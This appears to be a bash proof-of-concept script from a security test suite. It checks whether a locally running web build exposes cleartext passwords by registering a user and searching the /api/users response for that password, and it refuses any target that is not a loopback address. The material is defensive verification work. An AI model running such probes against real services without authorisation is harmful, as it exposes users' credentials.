#!/usr/bin/env bash
# Blue case owasp-007: single-target PoC variant "api_exposes_password".
# Register, then read the clear password back from the user list.
#
# Usage: api_exposes_password.sh BASE_URL DB_FILE
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
DB="${2:-}"
if [ -z "$DB" ] || [ ! -f "$DB" ]; then
  echo "variant: DB_FILE (the build's sqlite file) is required and must exist" >&2
  verdict inconclusive
fi
NONCE="$(date +%s)$$${RANDOM}"
PW="ares-variant-api-${NONCE}"
req -o /dev/null -X POST "$BASE/api/register" -H 'Content-Type: application/json' \
  -d "{\"email\":\"ares-v1-${NONCE}@acme.test\",\"password\":\"${PW}\"}" || verdict inconclusive
USERS=$(req "$BASE/api/users") || verdict inconclusive
echo "$USERS" | grep -q -F "$PW" && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
